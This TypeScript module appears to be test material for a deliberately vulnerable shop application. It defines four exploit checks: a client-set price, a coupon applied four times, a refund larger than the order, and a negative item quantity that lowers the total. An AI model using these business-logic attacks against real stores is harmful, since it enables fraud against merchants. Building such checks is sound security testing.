import type { Hole, Target } from '../../support/types.ts';

export const TO = { city: 'Leeds', postcode: 'LS1 4AP' };
export const customer = (target: Target, n: number) =>
  target.visitor().login(`customer${n}@mail.example`);

const LAMP = 2;
const TABLE = 1;

const priceFromClient: Hole = {
  id: 'shop-02',
  async exploit(target) {
    const buyer = await customer(target, 2);
    const items = [{ productId: TABLE, quantity: 1, price: 1 }];
    const { json } = await buyer.json('POST', '/api/orders', { items, ...TO });
    return json?.total === 1;
  },
};

const couponReplay: Hole = {
  id: 'shop-03',
  async exploit(target) {
    const buyer = await customer(target, 3);
    const totals: unknown[] = [];
    for (let use = 0; use < 4; use++) {
      const { json } = await buyer.json('POST', '/api/orders/1003/coupon', { code: 'WELCOME20' });
      totals.push(json?.total);
    }
    // 3900 less 20%, four times over.
    return totals[3] === 1598;
  },
};

const refundAboveOrder: Hole = {
  id: 'shop-07',
  async exploit(target) {
    const buyer = await customer(target, 4);
    await buyer.json('POST', '/api/orders/1004/refund', { amount: 390_000, reason: 'broken' });
    return (await buyer.get('/api/account')).json?.credit_cents >= 390_000;
  },
};

const negativeQuantity: Hole = {
  id: 'shop-09',
  async exploit(target) {
    const buyer = await customer(target, 5);
    const items = [
      { productId: TABLE, quantity: 1 },
      { productId: LAMP, quantity: -12 },
    ];
    const { json } = await buyer.json('POST', '/api/orders', { items, ...TO });
    return json?.total === 48_000 - 12 * 3_900;
  },
};

export const ORDERS: Hole[] = [priceFromClient, couponReplay, refundAboveOrder, negativeQuantity];
